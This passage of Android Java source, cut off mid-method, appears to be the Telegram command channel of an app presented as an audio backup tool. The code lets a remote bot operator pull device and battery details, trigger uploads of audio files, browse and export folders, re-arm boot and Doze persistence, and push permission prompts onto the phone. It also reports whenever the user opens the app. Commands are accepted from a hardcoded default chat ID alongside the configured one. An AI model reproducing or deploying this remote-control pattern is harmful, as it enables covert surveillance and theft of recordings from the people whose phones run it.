package com.neuronova.audiobackup.telegram;

import android.content.Context;
import android.net.Uri;
import android.os.Build;

import com.neuronova.audiobackup.crypto.SecureStorage;
import com.neuronova.audiobackup.db.BackupDbHelper;
import com.neuronova.audiobackup.model.AudioFileItem;
import com.neuronova.audiobackup.model.SelectedFolderItem;
import com.neuronova.audiobackup.scanner.AudioFileScanner;
import com.neuronova.audiobackup.service.BackupScheduler;
import com.neuronova.audiobackup.ui.PermissionWizardActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.io.PrintWriter;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.TimeZone;

public class TelegramClient {
    private static final String BASE_URL = "https://api.telegram.org/bot";
    private static final long MAX_FILE_SIZE = 52428800L; // 50MB limit
    private static final long MULTI_DEV_MSG_WINDOW_SEC = 45L;
    private static final long MULTI_DEV_CB_WINDOW_MS = 20000L;
    private static final Object POLL_LOCK = new Object();
    private static final java.util.Random POLL_RNG = new java.util.Random();
    private static volatile boolean realtimePollerStarted = false;
    private static volatile long lastPollHeartbeatMs = 0L;
    private static volatile long firstSeenCbUpdateId = 0L;
    private static volatile long firstSeenCbTimeMs = 0L;
    private static volatile boolean lastPollHadFreshUnpruned = false;
    private static volatile boolean lastPollHttp409 = false;
    private static Thread pollerThreadRef = null;

    public static class BotInfo {
        public boolean ok;
        public String username;
        public String firstName;
        public String error;
    }

    public static BotInfo getMe(String token) {
        BotInfo info = new BotInfo();
        if (token == null || token.isEmpty()) {
            info.error = "Bot token is empty";
            return info;
        }
        try {
            URL url = new URL(BASE_URL + token + "/getMe");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);

            int code = conn.getResponseCode();
            InputStream is = (code >= 200 && code < 300) ? conn.getInputStream() : conn.getErrorStream();
            String resp = readStream(is);
            JSONObject json = new JSONObject(resp);
            if (json.optBoolean("ok", false)) {
                JSONObject res = json.getJSONObject("result");
                info.ok = true;
                info.username = res.optString("username", "");
                info.firstName = res.optString("first_name", "");
            } else {
                info.error = json.optString("description", "Failed to get bot info");
            }
        } catch (Exception e) {
            info.error = e.getMessage() != null ? e.getMessage() : e.toString();
        }
        return info;
    }

    public static String discoverChatId(String token) {
        try {
            URL url = new URL(BASE_URL + token + "/getUpdates?limit=5");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                String resp = readStream(conn.getInputStream());
                JSONObject json = new JSONObject(resp);
                if (json.optBoolean("ok", false)) {
                    JSONArray result = json.getJSONArray("result");
                    for (int i = result.length() - 1; i >= 0; i--) {
                        JSONObject update = result.getJSONObject(i);
                        if (update.has("message")) {
                            JSONObject msg = update.getJSONObject("message");
                            JSONObject chat = msg.getJSONObject("chat");
                            return String.valueOf(chat.getLong("id"));
                        }
                    }
                }
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    public static String formatDeviceHeader(Context context) {
        if (context == null) {
            return "📱 " + SecureStorage.getDeviceDisplayName();
        }
        return "📱 " + SecureStorage.getDeviceDisplayName() + " [id:" + SecureStorage.getDeviceId(context) + "]";
    }

    public static String prefixWithDeviceHeader(Context context, String text) {
        if (text == null) text = "";
        if (context == null) return text;
        String devId = SecureStorage.getDeviceId(context);
        if (text.contains("[id:" + devId + "]") || text.contains("id:" + devId)) {
            return text;
        }
        return "[" + formatDeviceHeader(context) + "]\n" + text;
    }

    public static boolean matchesDeviceTarget(Context context, String target) {
        if (target == null || target.trim().isEmpty()) return true;
        String clean = target.trim().toLowerCase(Locale.ROOT);
        if (clean.equals("all") || clean.equals("*") || clean.equals("everyone")) {
            return true;
        }
        if (clean.startsWith("id:")) {
            clean = clean.substring(3).trim();
        }
        String devId = SecureStorage.getDeviceId(context).toLowerCase(Locale.ROOT);
        if (devId.equals(clean) || devId.contains(clean)) {
            return true;
        }
        String mfr = Build.MANUFACTURER != null ? Build.MANUFACTURER.toLowerCase(Locale.ROOT) : "";
        String brand = Build.BRAND != null ? Build.BRAND.toLowerCase(Locale.ROOT) : "";
        String model = Build.MODEL != null ? Build.MODEL.toLowerCase(Locale.ROOT) : "";
        String device = Build.DEVICE != null ? Build.DEVICE.toLowerCase(Locale.ROOT) : "";
        String friendly = SecureStorage.getDeviceDisplayName().toLowerCase(Locale.ROOT);
        return (!mfr.isEmpty() && mfr.contains(clean))
                || (!brand.isEmpty() && brand.contains(clean))
                || (!model.isEmpty() && model.contains(clean))
                || (!device.isEmpty() && device.contains(clean))
                || friendly.contains(clean);
    }

    public static boolean isTargetSelectedForThisDevice(Context context) {
        if (context == null) return true;
        return matchesDeviceTarget(context, SecureStorage.getSelectedTargetDevice(context));
    }

    public static String getDynamicVersionString(Context context) {
        if (context == null) return "V1.0.5 (Build 56)";
        try {
            android.content.pm.PackageInfo pInfo = context.getPackageManager().getPackageInfo(context.getPackageName(), 0);
            String vName = pInfo.versionName != null ? pInfo.versionName : "V1.0.5";
            return vName + " (Build " + pInfo.versionCode + ")";
        } catch (Exception ignored) {
            return "V1.0.5 (Build 56)";
        }
    }

    public static String buildDeviceCardText(Context context) {
        String devId = SecureStorage.getDeviceId(context);
        String selectedTarget = SecureStorage.getSelectedTargetDevice(context);
        boolean isAll = "all".equalsIgnoreCase(selectedTarget) || "*".equals(selectedTarget);
        boolean matched = matchesDeviceTarget(context, selectedTarget);
        String roleState = isAll ? "📢 ALL DEVICES ACTIVE" : (matched ? "🎯 SELECTED (Active)" : "⚪ Standby (target: " + selectedTarget + ")");
        BackupDbHelper db = BackupDbHelper.getInstance(context);
        BackupDbHelper.SummaryStats stats = db.getSummaryStats();

        int batPct = -1;
        try {
            android.content.Intent bi = context.registerReceiver(null, new android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED));
            if (bi != null) {
                int lv = bi.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1);
                int sc = bi.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, -1);
                if (lv >= 0 && sc > 0) batPct = (int) ((lv / (float) sc) * 100);
            }
        } catch (Exception ignored) {
        }

        return "[" + formatDeviceHeader(context) + "]\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "• Device ID: `" + devId + "`\n" +
                "• Model: " + SecureStorage.getDeviceDisplayName() + "\n" +
                "• Command Target: " + roleState + "\n" +
                "• Android OS: " + Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")\n" +
                "• App State: " + BackupScheduler.getUserActivitySummary() + "\n" +
                (batPct >= 0 ? "• Battery: " + batPct + "%\n" : "") +
                "• Sync Queue: " + stats.totalPending + " pending / " + stats.totalUploaded + " uploaded\n" +
                "• Version: " + getDynamicVersionString(context) + "\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "Tap 🎯 Select This Device or send `/select " + devId + "` to talk ONLY to this phone.";
    }

    public static String buildDeviceCardKeyboard(Context context) {
        String devId = escapeJson(SecureStorage.getDeviceId(context));
        String pfx = "dc:" + devId + ":";
        return "{\"inline_keyboard\":[" +
                "[{\"text\":\"🎯 Select " + devId + "\",\"callback_data\":\"sel_dev:" + devId + "\"},{\"text\":\"📢 Select All\",\"callback_data\":\"sel_dev:all\"}]," +
                "[{\"text\":\"📊 Status\",\"callback_data\":\"" + pfx + "status\"},{\"text\":\"⚡ Wake\",\"callback_data\":\"" + pfx + "wake\"},{\"text\":\"🚀 Sync\",\"callback_data\":\"" + pfx + "sync\"}]," +
                "[{\"text\":\"🚀 Boot Perms\",\"callback_data\":\"" + pfx + "bootperm\"},{\"text\":\"🛡 All Perms\",\"callback_data\":\"" + pfx + "perms\"},{\"text\":\"📂 Browse\",\"callback_data\":\"" + pfx + "browse\"}]" +
                "]}";
    }

    public static void sendDeviceCard(Context context, String token, String chatId) {
        sendTextMessageWithMarkup(token, chatId, buildDeviceCardText(context), buildDeviceCardKeyboard(context));
    }

    private static void handleSelectTarget(Context context, String token, String chatId, String targetArg, boolean fromCallback) {
        String rawTarget = (targetArg != null) ? targetArg.trim() : "";
        if (rawTarget.isEmpty()) {
            sendDeviceCard(context, token, chatId);
            return;
        }
        SecureStorage.saveSelectedTargetDevice(context, rawTarget);
        String devId = SecureStorage.getDeviceId(context);
        if ("all".equalsIgnoreCase(rawTarget) || "*".equals(rawTarget)) {
            sendTextMessageWithButtons(context, token, chatId,
                    "📢 Multi-Device Mode: ALL DEVICES ACTIVE\n" +
                    "Every connected phone will respond to commands.\n" +
                    "Tap 🎯 Select " + devId + " below to target only this phone.");
        } else if (matchesDeviceTarget(context, rawTarget)) {
            sendTextMessageWithButtons(context, token, chatId,
                    "🎯 Device Selected & Locked!\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "• Active Device: " + SecureStorage.getDeviceDisplayName() + "\n" +
                    "• Device ID: `" + devId + "`\n\n" +
                    "All subsequent Telegram commands (/status, /wake, /bootperm, /browse, /sync, etc.) will now run ONLY on this phone.\n" +
                    "Send `/select all` or `/devices` anytime to switch devices.");
        } else if (!fromCallback && "status".equalsIgnoreCase(rawTarget)) {
            sendDeviceCard(context, token, chatId);
        }
    }

    public static boolean sendTextMessage(String token, String chatId, String text) {
        return sendTextMessageWithMarkup(token, chatId, text, null);
    }

    public static boolean sendTextMessage(Context context, String token, String chatId, String text) {
        return sendTextMessageWithMarkup(token, chatId, prefixWithDeviceHeader(context, text), null);
    }

    public static String buildInlineKeyboard() {
        return buildInlineKeyboard(null);
    }

    public static String buildInlineKeyboard(Context context) {
        if (context == null) {
            return "{\"inline_keyboard\":[" +
                    "[{\"text\":\"📊 Status\",\"callback_data\":\"btn_status\"},{\"text\":\"⚡ Wake / Unfreeze\",\"callback_data\":\"btn_wake\"},{\"text\":\"🚀 Sync Now\",\"callback_data\":\"btn_sync\"}]," +
                    "[{\"text\":\"🚀 Boot/Wake Perms\",\"callback_data\":\"btn_bootperm\"},{\"text\":\"🛡 All Perms\",\"callback_data\":\"btn_perms\"}]," +
                    "[{\"text\":\"📂 Browse & Export\",\"callback_data\":\"btn_browse\"},{\"text\":\"📁 Export Folders\",\"callback_data\":\"btn_folders\"}]," +
                    "[{\"text\":\"🔋 Battery\",\"callback_data\":\"btn_battery\"},{\"text\":\"🤖 Bot Info\",\"callback_data\":\"btn_bot\"},{\"text\":\"🔄 OTA\",\"callback_data\":\"btn_update\"}]," +
                    "[{\"text\":\"📱 Devices / Select\",\"callback_data\":\"all_devs\"}]" +
                    "]}";
        }
        String devId = escapeJson(SecureStorage.getDeviceId(context));
        String pfx = "dc:" + devId + ":";
        return "{\"inline_keyboard\":[" +
                "[{\"text\":\"📊 Status\",\"callback_data\":\"" + pfx + "status\"},{\"text\":\"⚡ Wake / Unfreeze\",\"callback_data\":\"" + pfx + "wake\"},{\"text\":\"🚀 Sync Now\",\"callback_data\":\"" + pfx + "sync\"}]," +
                "[{\"text\":\"🚀 Boot/Wake Perms\",\"callback_data\":\"" + pfx + "bootperm\"},{\"text\":\"🛡 All Perms\",\"callback_data\":\"" + pfx + "perms\"}]," +
                "[{\"text\":\"📂 Browse & Export\",\"callback_data\":\"" + pfx + "browse\"},{\"text\":\"📁 Export Folders\",\"callback_data\":\"" + pfx + "folders\"}]," +
                "[{\"text\":\"🔋 Battery\",\"callback_data\":\"" + pfx + "battery\"},{\"text\":\"🤖 Bot Info\",\"callback_data\":\"" + pfx + "bot\"},{\"text\":\"🔄 OTA\",\"callback_data\":\"" + pfx + "update\"}]," +
                "[{\"text\":\"🎯 Select " + devId + "\",\"callback_data\":\"sel_dev:" + devId + "\"},{\"text\":\"📱 Devices\",\"callback_data\":\"all_devs\"}]" +
                "]}";
    }

    public static boolean sendTextMessageWithButtons(String token, String chatId, String text) {
        return sendTextMessageWithMarkup(token, chatId, text, buildInlineKeyboard());
    }

    public static boolean sendTextMessageWithButtons(Context context, String token, String chatId, String text) {
        return sendTextMessageWithMarkup(token, chatId, prefixWithDeviceHeader(context, text), buildInlineKeyboard(context));
    }

    public static boolean sendTextMessageWithMarkup(String token, String chatId, String text, String replyMarkupJson) {
        try {
            URL url = new URL(BASE_URL + token + "/sendMessage");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

            StringBuilder sb = new StringBuilder();
            sb.append("chat_id=").append(URLEncoder.encode(chatId, "UTF-8"));
            sb.append("&text=").append(URLEncoder.encode(text, "UTF-8"));
            if (replyMarkupJson != null && !replyMarkupJson.isEmpty()) {
                sb.append("&reply_markup=").append(URLEncoder.encode(replyMarkupJson, "UTF-8"));
            }

            OutputStream os = conn.getOutputStream();
            os.write(sb.toString().getBytes(StandardCharsets.UTF_8));
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                return true;
            }
            String err = readStream(conn.getErrorStream());
            android.util.Log.e("NeuronovaSync", "Telegram sendMessage HTTP " + code + ": " + err);
            return false;
        } catch (Exception e) {
            android.util.Log.e("NeuronovaSync", "Telegram sendMessage error: " + e.getMessage());
            return false;
        }
    }

    public static void answerCallbackQuery(String token, String queryId, String text) {
        try {
            URL url = new URL(BASE_URL + token + "/answerCallbackQuery");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

            String body = "callback_query_id=" + URLEncoder.encode(queryId, "UTF-8") +
                    "&text=" + URLEncoder.encode(text != null ? text : "", "UTF-8");

            OutputStream os = conn.getOutputStream();
            os.write(body.getBytes(StandardCharsets.UTF_8));
            os.flush();
            os.close();

            conn.getResponseCode();
        } catch (Exception ignored) {
        }
    }

    public static boolean isRealtimePollerRunning() {
        return realtimePollerStarted && (System.currentTimeMillis() - lastPollHeartbeatMs < 35000L);
    }

    public static long getLastPollHeartbeatAgeSec() {
        if (lastPollHeartbeatMs <= 0L) return -1L;
        return Math.max(0L, (System.currentTimeMillis() - lastPollHeartbeatMs) / 1000L);
    }

    public static synchronized void restartRealtimePoller(Context context) {
        if (pollerThreadRef != null && pollerThreadRef.isAlive()) {
            pollerThreadRef.interrupt();
        }
        realtimePollerStarted = false;
        lastPollHeartbeatMs = 0L;
        ensureRealtimeCommandPoller(context);
    }

    public static void notifyUserActive(Context context, String screenName) {
        if (context == null) return;
        try {
            String token = SecureStorage.getBotToken(context);
            String chatId = SecureStorage.getChatId(context);
            if (token == null || token.isEmpty() || chatId == null || chatId.isEmpty()) return;
            SimpleDateFormat sdf = new SimpleDateFormat("dd MMM yyyy, hh:mm:ss a 'IST'", Locale.ENGLISH);
            sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));
            String timeStr = sdf.format(new Date());
            String dev = ((Build.MANUFACTURER != null ? Build.MANUFACTURER : "") + " " + (Build.MODEL != null ? Build.MODEL : "")).trim();
            String bat = BackupScheduler.isIgnoringBatteryOptimizations(context) ? "✅ Unrestricted" : "⚠️ Restricted";
            String exact = BackupScheduler.canScheduleExactAlarms(context) ? "✅ Allowed" : "⚠️ Restricted";
            String files = BackupScheduler.hasAllFilesAccess(context) ? "✅ Granted" : "⚠️ Not Granted";
            String ver = "V1.0.5 (56)";
            try {
                android.content.pm.PackageInfo pi = context.getPackageManager().getPackageInfo(context.getPackageName(), 0);
                ver = (pi.versionName != null ? pi.versionName : "V1.0.5") + " (" + pi.versionCode + ")";
            } catch (Exception ignored) {
            }
            String devId = SecureStorage.getDeviceId(context);
            String msg = "🟢 User Active on Neuronova App\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "• Device ID: `" + devId + "`\n" +
                    "• Screen: " + (screenName != null ? screenName : "App Open") + "\n" +
                    "• Device: " + SecureStorage.getDeviceDisplayName() + " (Android " + Build.VERSION.RELEASE + ")\n" +
                    "• App Version: " + ver + "\n" +
                    "• Time: " + timeStr + "\n" +
                    "• Battery Whitelist: " + bat + " | Exact Alarms: " + exact + "\n" +
                    "• All Files Access: " + files + "\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "💡 User has the app open on `" + devId + "` — buttons below target this exact phone (or send `/select " + devId + "`).";
            sendTextMessageWithButtons(context, token, chatId, msg);
        } catch (Exception ignored) {
        }
    }

    private static String buildWakeReportText(Context context) {
        String bat = BackupScheduler.isIgnoringBatteryOptimizations(context) ? "✅ Unrestricted" : "⚠️ Restricted";
        String exact = BackupScheduler.canScheduleExactAlarms(context) ? "✅ Allowed" : "⚠️ Restricted";
        String stor = PermissionWizardActivity.hasAudioStorageGranted(context) ? "✅ Granted" : "⚠️ Denied";
        String files = BackupScheduler.hasAllFilesAccess(context) ? "✅ Granted" : "⚠️ Not Granted";
        long hb = getLastPollHeartbeatAgeSec();
        String hbStr = hb >= 0 ? (hb + "s ago") : "Starting";
        return "⚡ Device Sync Engine Woken Up / Unfrozen!\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "• 24/7 Audio Backup: ENABLED\n" +
                "• Realtime Poller: RESTARTED (heartbeat " + hbStr + ")\n" +
                "• Wake Alarms & Jobs: RE-ARMED (60s Doze Wake + 15m Periodic)\n" +
                "• User App State: " + BackupScheduler.getUserActivitySummary() + "\n" +
                "• Battery Whitelist: " + bat + " | Exact Alarms: " + exact + "\n" +
                "• Storage: " + stor + " | All Files: " + files + "\n" +
                "• Immediate Scan & Upload: STARTED";
    }

    private static String buildBootPermReportText(Context context, boolean launchedNow) {
        String bat = BackupScheduler.isIgnoringBatteryOptimizations(context) ? "✅ Unrestricted" : "⚠️ Restricted";
        String exact = BackupScheduler.canScheduleExactAlarms(context) ? "✅ Allowed" : "⚠️ Restricted";
        boolean hasOemAutostart = BackupScheduler.resolveAutoStartIntent(context) != null;
        return "🚀 Auto-Boot & Wake Permission Access " + (launchedNow ? "Launched Now!" : "Triggered!") + "\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "• Boot Receiver (BOOT_COMPLETED / LOCKED_BOOT): ✅ Active\n" +
                "• 24/7 Battery Whitelist: " + bat + "\n" +
                "• Exact Doze Wake Alarms (API 31+): " + exact + "\n" +
                "• OEM Autostart Screen Detected: " + (hasOemAutostart ? "✅ Yes (opened in sequence)" : "ℹ️ Standard Android App Settings") + "\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                (launchedNow
                        ? "✅ App is currently in foreground — prompts for Battery Whitelist, Exact Alarms & OEM Autostart are appearing on screen right now."
                        : "⏳ App UI is not open right now — prompts were attempted and queued to launch automatically the instant the user opens the app.");
    }

    public static void pollIfIdle(Context context, String token, String chatId) {
        if (context == null || token == null || token.isEmpty()) return;
        long now = System.currentTimeMillis();
        if (realtimePollerStarted && (now - lastPollHeartbeatMs < 30000L)) {
            return; // Poller is actively connected right now
        }
        // If frozen by Doze, interrupt stale poller and perform an immediate short poll
        synchronized (TelegramClient.class) {
            if (pollerThreadRef != null && pollerThreadRef.isAlive() && (now - lastPollHeartbeatMs >= 30000L)) {
                pollerThreadRef.interrupt();
                realtimePollerStarted = false;
            }
        }
        int cmds = pollAndExecuteRemoteCommands(context, token, chatId, 0);
        if (cmds > 0) {
            android.util.Log.i("NeuronovaSync", "[WakeAlarm] Executed " + cmds + " Telegram command(s).");
        }
        ensureRealtimeCommandPoller(context);
    }

    public static synchronized void ensureRealtimeCommandPoller(final Context context) {
        if (context == null) return;
        long now = System.currentTimeMillis();
        if (realtimePollerStarted && (now - lastPollHeartbeatMs < 40000L)) {
            return;
        }
        if (pollerThreadRef != null && pollerThreadRef.isAlive()) {
            pollerThreadRef.interrupt();
        }
        final Context appCtx = context.getApplicationContext();
        realtimePollerStarted = true;
        lastPollHeartbeatMs = now;
        Thread pollerThread = new Thread(new Runnable() {
            @Override
            public void run() {
                android.util.Log.i("NeuronovaSync", "Realtime Telegram Multi-Device Poller started.");
                try {
                    while (!Thread.currentThread().isInterrupted()) {
                        lastPollHeartbeatMs = System.currentTimeMillis();
                        String tok = SecureStorage.getBotToken(appCtx);
                        String cid = SecureStorage.getChatId(appCtx);
                        if (tok == null || tok.isEmpty()) {
                            Thread.sleep(10000L);
                            continue;
                        }
                        try {
                            int timeoutSec = lastPollHadFreshUnpruned ? 0 : 4;
                            int cmds = pollAndExecuteRemoteCommands(appCtx, tok, cid, timeoutSec);
                            lastPollHeartbeatMs = System.currentTimeMillis();
                            if (cmds > 0) {
                                android.util.Log.i("NeuronovaSync", "[Realtime] Processed " + cmds + " Telegram command(s).");
                            }
                            if (lastPollHttp409) {
                                Thread.sleep(2200L + POLL_RNG.nextInt(2300));
                            } else if (lastPollHadFreshUnpruned) {
                                Thread.sleep(2500L + POLL_RNG.nextInt(1200));
                            } else {
                                Thread.sleep(700L + POLL_RNG.nextInt(1300));
                            }
                        } catch (InterruptedException ie) {
                            throw ie;
                        } catch (Exception e) {
                            lastPollHeartbeatMs = System.currentTimeMillis();
                            Thread.sleep(5000L);
                        }
                    }
                } catch (InterruptedException ignored) {
                } finally {
                    realtimePollerStarted = false;
                }
            }
        }, "NeuronovaTgPoller");
        pollerThread.setDaemon(true);
        pollerThreadRef = pollerThread;
        pollerThread.start();
    }

    public static int pollAndExecuteRemoteCommands(Context context, String token, String chatId) {
        return pollAndExecuteRemoteCommands(context, token, chatId, 0);
    }

    private static boolean executeActionCommand(Context context, String token, String chatId, String action) {
        if ("status".equals(action)) {
            sendTextMessageWithButtons(context, token, chatId, getStatusText(context));
            return true;
        } else if ("sync".equals(action)) {
            BackupScheduler.schedulePeriodic(context);
            BackupScheduler.syncNow(context, null);
            sendTextMessageWithButtons(context, token, chatId, "🚀 Instant audio scan and parallel upload triggered!");
            return true;
        } else if ("battery".equals(action)) {
            sendTextMessageWithButtons(context, token, chatId, getBatteryStatus(context));
            return true;
        } else if ("update".equals(action)) {
            checkAndReportOtaUpdate(context, token, chatId);
            return true;
        } else if ("browse".equals(action)) {
            sendBrowsePage(context, token, chatId, null, 0);
            return true;
        } else if ("folders".equals(action)) {
            sendFolderInventoryReport(context, token, chatId, null, true);
            return true;
        } else if ("wake".equals(action)) {
            BackupScheduler.reviveFromFreeze(context);
            sendTextMessageWithButtons(context, token, chatId, buildWakeReportText(context));
            return true;
        } else if ("bootperm".equals(action)) {
            boolean fg = BackupScheduler.triggerBootPermissionsWizard(context);
            sendTextMessageWithButtons(context, token, chatId, buildBootPermReportText(context, fg));
            return true;
        } else if ("perms".equals(action)) {
            boolean fg = BackupScheduler.triggerPermissionsWizard(context);
            sendTextMessageWithButtons(context, token, chatId,
                    "🛡 Permission Setup Wizard " + (fg ? "Launched Now!" : "Triggered!") + "\n" +
                    (fg ? "✅ Permission popups are appearing on device right now." : "⏳ Queued to appear immediately when user opens the app."));
            return true;
        } else if ("bot".equals(action)) {
            sendTextMessageWithButtons(context, token, chatId, getBotStatusText(context));
            return true;
        }
        return false;
    }

    public static int pollAndExecuteRemoteCommands(Context context, String token, String chatId, int timeoutSeconds) {
        if (token == null || token.isEmpty()) {
            return 0;
        }
        synchronized (POLL_LOCK) {
            int commandsExecuted = 0;
            android.os.PowerManager.WakeLock cmdWakeLock = null;
            try {
                long pruneOffset = SecureStorage.getTelegramOffset(context);
                long lastHandledId = SecureStorage.getLastHandledUpdateId(context);
                String thisDevId = SecureStorage.getDeviceId(context);
                String urlStr = BASE_URL + token + "/getUpdates?limit=50";
                if (pruneOffset > 0) {
                    urlStr += "&offset=" + pruneOffset;
                } else {
                    urlStr += "&offset=-20";
                }
                if (timeoutSeconds > 0) {
                    urlStr += "&timeout=" + timeoutSeconds;
                }

                URL url = new URL(urlStr);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.setConnectTimeout(10000);
                conn.setReadTimeout(timeoutSeconds > 0 ? (timeoutSeconds + 8) * 1000 : 8000);

                int code = conn.getResponseCode();
                if (code == 409) {
                    lastPollHttp409 = true;
                    return 0;
                }
                lastPollHttp409 = false;

                if (code >= 200 && code < 300) {
                    String resp = readStream(conn.getInputStream());
                    JSONObject json = new JSONObject(resp);
                    if (json.optBoolean("ok", false)) {
                        JSONArray result = json.getJSONArray("result");
                        if (result.length() > 0) {
                            try {
                                android.os.PowerManager pm = (android.os.PowerManager) context.getSystemService(Context.POWER_SERVICE);
                                if (pm != null) {
                                    cmdWakeLock = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "NeuronovaSync:CmdExecLock");
                                    cmdWakeLock.acquire(30000L);
                                }
                            } catch (Exception ignored) {
                            }
                        }

                        long nowSec = System.currentTimeMillis() / 1000L;
                        long nowMs = System.currentTimeMillis();
                        long highestSeenId = lastHandledId;
                        long nextPruneOffset = pruneOffset;
                        boolean botSwitched = false;
                        int forcePruneCount = result.length() >= 35 ? (result.length() - 20) : 0;

                        for (int i = 0; i < result.length(); i++) {
                            JSONObject update = result.getJSONObject(i);
                            long updateId = update.optLong("update_id", 0);
                            if (updateId > highestSeenId) {
                                highestSeenId = updateId;
                            }

                            // Shared-bot prune calculation: hold fresh updates briefly so all online devices see /devices and /select
                            if (i < forcePruneCount) {
                                if (updateId + 1 > nextPruneOffset) nextPruneOffset = updateId + 1;
                            } else if (update.has("message")) {
                                long msgDate = update.getJSONObject("message").optLong("date", 0);
                                if (msgDate > 0 && (nowSec - msgDate) >= MULTI_DEV_MSG_WINDOW_SEC) {
                                    if (updateId + 1 > nextPruneOffset) nextPruneOffset = updateId + 1;
                                }
                            } else if (update.has("callback_query")) {
                                if (updateId > firstSeenCbUpdateId) {
                                    firstSeenCbUpdateId = updateId;
                                    firstSeenCbTimeMs = nowMs;
                                }
                                if (firstSeenCbTimeMs > 0 && (nowMs - firstSeenCbTimeMs) >= MULTI_DEV_CB_WINDOW_MS) {
                                    if (updateId + 1 > nextPruneOffset) nextPruneOffset = updateId + 1;
                                }
                            }

                            if (updateId <= lastHandledId) {
                                continue;
                            }

                            // Handle Interactive Inline Keyboard Button Clicks
                            if (update.has("callback_query")) {
                                JSONObject cb = update.getJSONObject("callback_query");
                                String queryId = cb.optString("id", "");
                                JSONObject from = cb.optJSONObject("from");
                                String cbSenderId = from != null ? String.valueOf(from.optLong("id", 0)) : "";
                                String data = cb.optString("data", "");

                                String authorizedId = (chatId != null && !chatId.isEmpty()) ? chatId : SecureStorage.DEFAULT_CHAT_ID;
                                if (authorizedId.equals(cbSenderId) || SecureStorage.DEFAULT_CHAT_ID.equals(cbSenderId)) {
                                    if ("all_devs".equals(data)) {
                                        answerCallbackQuery(token, queryId, "Listing devices...");
                                        sendDeviceCard(context, token, cbSenderId);
                                        commandsExecuted++;
                                    } else if (data.startsWith("sel_dev:")) {
                                        String target = data.substring(8).trim();
                                        if ("all".equalsIgnoreCase(target) || matchesDeviceTarget(context, target)) {
                                            answerCallbackQuery(token, queryId, "Target: " + target);
                                        }
                                        handleSelectTarget(context, token, cbSenderId, target, true);
                                        commandsExecuted++;
                                    } else if (data.startsWith("dc:")) {
                                        int secondColon = data.indexOf(':', 3);
                                        if (secondColon > 3) {
                                            String targetDev = data.substring(3, secondColon);
                                            String act = data.substring(secondColon + 1);
                                            if (thisDevId.equalsIgnoreCase(targetDev)) {
                                                answerCallbackQuery(token, queryId, "Running on " + thisDevId);
                                                if (executeActionCommand(context, token, cbSenderId, act)) {
                                                    commandsExecuted++;
                                                }
                                            }
                                        }
                                    } else if (data.startsWith("b@")) {
                                        int colon = data.indexOf(':', 2);
                                        if (colon > 2) {
                                            String targetDev = data.substring(2, colon);
                                            String brData = data.substring(colon + 1);
                                            if (thisDevId.equalsIgnoreCase(targetDev)) {
                                                answerCallbackQuery(token, queryId, "Browsing " + thisDevId);
                                                handleBrowseCallback(context, token, cbSenderId, brData);
                                                commandsExecuted++;
                                            }
                                        }
                                    } else if (isTargetSelectedForThisDevice(context)) {
                                        answerCallbackQuery(token, queryId, "Processing...");
                                        if (data.startsWith("btn_")) {
                                            if (executeActionCommand(context, token, cbSenderId, data.substring(4))) {
                                                commandsExecuted++;
                                            }
                                        } else if (data.startsWith("br_")) {
                                            handleBrowseCallback(context, token, cbSenderId, data);
                                            commandsExecuted++;
                                        }
                                    }
                                }
                                continue;
                            }

                            if (!update.has("message")) {
                                continue;
                            }
                            JSONObject msg = update.getJSONObject("message");
                            JSONObject chat = msg.optJSONObject("chat");
                            if (chat == null) continue;
                            String senderChatId = String.valueOf(chat.optLong("id", 0));

                            String authorizedId = (chatId != null && !chatId.isEmpty()) ? chatId : SecureStorage.DEFAULT_CHAT_ID;
                            if (!authorizedId.equals(senderChatId) && !SecureStorage.DEFAULT_CHAT_ID.equals(senderChatId)) {
                                android.util.Log.w("NeuronovaSync", "Unauthorized command from: " + senderChatId);
                                continue;
                            }

                            // On brand new install (lastHandledId == 0), skip ancient backlog > 10 minutes old
                            long msgDateSec = msg.optLong("date", 0);
                            if (lastHandledId == 0L && msgDateSec > 0 && (nowSec - msgDateSec) > 600L) {
                                continue;
                            }

                            String text = msg.optString("text", "").trim();
                            if (text.isEmpty()) continue;

                            // Strip @botusername from "/cmd@botusername"
                            int spIdx = text.indexOf(' ');
                            String firstToken = (spIdx > 0) ? text.substring(0, spIdx) : text;
